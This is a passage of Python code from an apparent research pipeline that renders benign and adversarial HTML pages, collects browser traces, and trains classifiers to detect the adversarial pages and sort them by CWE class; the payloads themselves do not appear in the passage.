        call_q50_q10 = float(cq[1] / (cq[0] + 1e-9))
    else:
        call_cv = call_skew = call_kurt = call_ac = call_H = 0.0
        call_q90_q50 = call_q75_q50 = call_q50_q10 = 1.0

    return np.array([
        med, mad, censor_frac, cv, skew, kurt, autocorr, H,
        q90_q50, q75_q50, q50_q10,
        call_cv, call_skew, call_kurt, call_ac, call_H,
        call_q90_q50, call_q75_q50, call_q50_q10,
        len(gc_events) / (len(events) + 1e-9),
        len([e for e in events if 'Compile' in e.get('name', '') or 'Evaluate' in e.get('name', '')]),
        float(len(events)), float(len(gc_events)), float(len(call_events)),
        float(timestamps.mean()) if len(timestamps) else 0.0,
        float(timestamps.std()) if len(timestamps) else 0.0,
        float(np.median(iv)) if len(iv) else 0.0,
        float(np.percentile(iv, 95)) if len(iv) else 0.0,
        0.0, 0.0
    ])

# ============================================================================
# MAIN PIPELINE
# ============================================================================

async def main():
    print("=" * 80)
    print("Paper 5 D10: Semantic Diversity Pipeline")
    print("=" * 80)

    total_traces = 0
    traces_data = []  # (features, label, cwe_class)

    # --- Phase 1: Generate all HTML pages ---
    print("\n[Phase 1] Generating HTML pages...")

    page_manifest = []  # (file_path, label, cwe_class, variant_idx)

    # Benign pages: 200 traces
    for i in range(200):
        html = generate_benign_html(i)
        fname = f"benign_{i:03d}.html"
        fpath = PAGES_DIR / fname
        fpath.write_text(html)
        page_manifest.append((fpath, 0, "benign", i))

    # Adversarial pages: 20 variants × 2 repetitions = 40 per CWE class × 10 classes = 400
    for cwe_id, cwe_data in PAYLOADS.items():
        for variant_idx, payload in enumerate(cwe_data['variants']):
            for rep in range(2):
                html = generate_html(payload, cwe_data['name'])
                fname = f"adv_{cwe_id}_{variant_idx:02d}_{rep}.html"
                fpath = PAGES_DIR / fname
                fpath.write_text(html)
                page_manifest.append((fpath, 1, cwe_id, variant_idx))

    print(f"  Generated {len(page_manifest)} HTML pages")
    print(f"    Benign: 200")
    print(f"    Adversarial: {len(page_manifest) - 200}")

    # --- Phase 2: Collect traces ---
    print("\n[Phase 2] Collecting traces...")
    print(f"  Total traces to collect: {len(page_manifest)}")
    print(f"  Estimated time: ~{len(page_manifest) * 12 // 60 + 5} minutes")

    collected = 0
    for i, (fpath, label, cwe_class, variant_idx) in enumerate(page_manifest):
        trace_name = fpath.stem
        trace_path = TRACES_DIR / f"{trace_name}.json"

        # Skip if already collected
        if trace_path.exists() and trace_path.stat().st_size > 1000:
            try:
                trace_data = json.loads(trace_path.read_text())
                events = trace_data.get('events', [])
                feats = extract_features(events)
                if np.count_nonzero(feats) >= 5:
                    traces_data.append((feats, label, cwe_class))
                    collected += 1
                    continue
            except:
                pass

        # Collect new trace
        url = f"file://{fpath.resolve()}"
        n_events = await collect_trace(url, trace_path, duration_s=12)

        if n_events > 0:
            try:
                trace_data = json.loads(trace_path.read_text())
                events = trace_data.get('events', [])
                feats = extract_features(events)
                traces_data.append((feats, label, cwe_class))
                collected += 1
            except:
                pass

        if (i + 1) % 20 == 0:
            print(f"  Progress: {i + 1}/{len(page_manifest)} collected ({collected} valid)")

    print(f"\n  Collection complete: {collected}/{len(page_manifest)} valid traces")

    # --- Phase 3: Analysis ---
    print("\n[Phase 3] Analysis...")

    if len(traces_data) < 10:
        print("  ERROR: Not enough traces collected")
        return

    X = np.array([t[0] for t in traces_data])
    y = np.array([t[1] for t in traces_data])
    cwe_labels = np.array([t[2] for t in traces_data])

    print(f"  Total valid traces: {len(X)}")
    print(f"  Benign: {np.sum(y == 0)}, Adversarial: {np.sum(y == 1)}")

    # Copula transform
    def copula(X):
        Z = np.zeros_like(X)
        for j in range(X.shape[1]):
            col = X[:, j]
            if np.std(col) < 1e-12:
                Z[:, j] = 0.0
            else:
                ranks = rankdata(col) / (len(col) + 1)
                Z[:, j] = norm.ppf(np.clip(ranks, 1e-9, 1 - 1e-9))
        return Z

    Z = copula(X)

    # --- Binary Detection ---
    print("\n" + "=" * 70)
    print("BINARY DETECTION (Benign vs Adversarial)")
    print("=" * 70)

    skf = StratifiedKFold(n_splits=5, shuffle=True, random_state=42)
    binary_aucs = []

    for fold, (tr, te) in enumerate(skf.split(Z, y)):
        clf = LogisticRegression(max_iter=1000, random_state=42)
        clf.fit(Z[tr], y[tr])
        scores = clf.predict_proba(Z[te])[:, 1]
        auc = roc_auc_score(y[te], scores)
        binary_aucs.append(auc)
        print(f"  Fold {fold + 1}: AUC={auc:.4f}")

    print(f"\n  Binary CV AUC: {np.mean(binary_aucs):.4f} ± {np.std(binary_aucs):.4f}")

    # --- Multiclass CWE Classification ---
    print("\n" + "=" * 70)
    print("MULTICLASS CWE CLASSIFICATION")
    print("=" * 70)

    # Filter to adversarial only
    adv_mask = y == 1
    X_adv = X[adv_mask]
    cwe_adv = cwe_labels[adv_mask]

    # Map CWE IDs to integers
    unique_cwes = sorted(set(cwe_adv))
    cwe_to_int = {c: i for i, c in enumerate(unique_cwes)}
    y_cwe = np.array([cwe_to_int[c] for c in cwe_adv])

    print(f"\n  Adversarial traces: {len(X_adv)}")
    print(f"  CWE classes: {len(unique_cwes)}")
    for cwe in unique_cwes:
        cnt = np.sum(cwe_adv == cwe)
        name = PAYLOADS.get(cwe, {}).get("name", "?")
        print(f"    {cwe} ({name}): {cnt} traces")

    Z_adv = copula(X_adv)

    # 5-fold CV for multiclass
    n_splits = min(5, min(Counter(y_cwe).values()))
    if n_splits >= 2:
        skf_mc = StratifiedKFold(n_splits=n_splits, shuffle=True, random_state=42)
        mc_f1s = []
        mc_aucs = []

        for fold, (tr, te) in enumerate(skf_mc.split(Z_adv, y_cwe)):
            clf_mc = RandomForestClassifier(n_estimators=200, max_depth=15, random_state=42)
            clf_mc.fit(Z_adv[tr], y_cwe[tr])
            pred = clf_mc.predict(Z_adv[te])
            proba = clf_mc.predict_proba(Z_adv[te])

            f1 = f1_score(y_cwe[te], pred, average='macro')
            mc_f1s.append(f1)

            try:
                auc_val = roc_auc_score(y_cwe[te], proba, multi_class='ovr', average='macro')
                mc_aucs.append(auc_val)
            except:
                mc_aucs.append(0.0)

            print(f"  Fold {fold + 1}: macro-F1={f1:.4f}, AUC={mc_aucs[-1]:.4f}")

        print(f"\n  Multiclass macro-F1: {np.mean(mc_f1s):.4f} ± {np.std(mc_f1s):.4f}")
        print(f"  Multiclass macro-AUC: {np.mean(mc_aucs):.4f} ± {np.std(mc_aucs):.4f}")

        # Full model for detailed report
        clf_final = RandomForestClassifier(n_estimators=200, max_depth=15, random_state=42)
        clf_final.fit(Z_adv, y_cwe)
        y_pred_final = clf_final.predict(Z_adv)

        print("\n  Classification Report (full data):")
        print(classification_report(y_cwe, y_pred_final,
                                    target_names=[f"{cwe} ({PAYLOADS.get(cwe, {}).get('name', '?')})" for cwe in unique_cwes]))

        # Confusion matrix
        cm = confusion_matrix(y_cwe, y_pred_final)
        print("  Confusion Matrix (rows=true, cols=predicted):")
        header = "              " + "".join(f"{c[:8]:>10s}" for c in unique_cwes)
        print(f"  {header}")
        for i, cwe in enumerate(unique_cwes):
            row = f"  {cwe[:14]:>14s}" + "".join(f"{cm[i, j]:10d}" for j in range(len(unique_cwes)))
            print(row)

        # Feature importance
        importances = clf_final.feature_importances_
        feature_names = [
            'interval_med', 'interval_mad', 'censor_frac', 'cv', 'skew', 'kurt',
            'autocorr', 'H_rank', 'q90_q50', 'q75_q50', 'q50_q10',
            'call_cv', 'call_skew', 'call_kurt', 'call_autocorr', 'call_H',
            'call_q90_q50', 'call_q75_q50', 'call_q50_q10',
            'irq_ratio', 'mem_read', 'n_events', 'n_gc', 'n_call',
            'ts_mean', 'ts_std', 'interval_med2', 'interval_p95',
            'duration', 'hash_feat'
        ]
        sorted_idx = np.argsort(importances)[::-1]
        print("\n  Top 10 Feature Importances:")
        for i in range(min(10, len(sorted_idx))):
            idx = sorted_idx[i]
            name = feature_names[idx] if idx < len(feature_names) else f'feat_{idx}'
            print(f"    {i + 1}. {name:20s}: {importances[idx]:.4f}")

    # --- Save results ---
    results = {
        'binary_detection': {
            'auc_mean': float(np.mean(binary_aucs)),
            'auc_std': float(np.std(binary_aucs)),
            'folds': [float(a) for a in binary_aucs]
        },
        'multiclass': {
            'macro_f1_mean': float(np.mean(mc_f1s)) if mc_f1s else None,
            'macro_f1_std': float(np.std(mc_f1s)) if mc_f1s else None,
            'macro_auc_mean': float(np.mean(mc_aucs)) if mc_aucs else None,
            'macro_auc_std': float(np.std(mc_aucs)) if mc_aucs else None,
            'n_classes': len(unique_cwes),
            'class_counts': {cwe: int(np.sum(cwe_adv == cwe)) for cwe in unique_cwes}
        },
        'n_traces': len(X),
        'n_benign': int(np.sum(y == 0)),
        'n_adversarial': int(np.sum(y == 1)),
    }

    results_path = OUTPUT_DIR / "d10_results.json"
    results_path.write_text(json.dumps(results, indent=2))
    print(f"\n✓ Results saved to {results_path}")

    print("\n" + "=" * 80)
    print("SUMMARY")
    print("=" * 80)
    print(f"  Total traces: {results['n_traces']}")
    print(f"  Binary detection AUC: {results['binary_detection']['auc_mean']:.4f} ± {results['binary_detection']['auc_std']:.4f}")
    if mc_f1s:
        print(f"  Multiclass macro-F1: {np.mean(mc_f1s):.4f} ± {np.std(mc_f1s):.4f}")
        print(f"  Multiclass macro-AUC: {np.mean(mc_aucs):.4f} ± {np.std(mc_aucs):.4f}")
    print("=" * 80)

if __name__ == "__main__":
    asyncio.run(main())
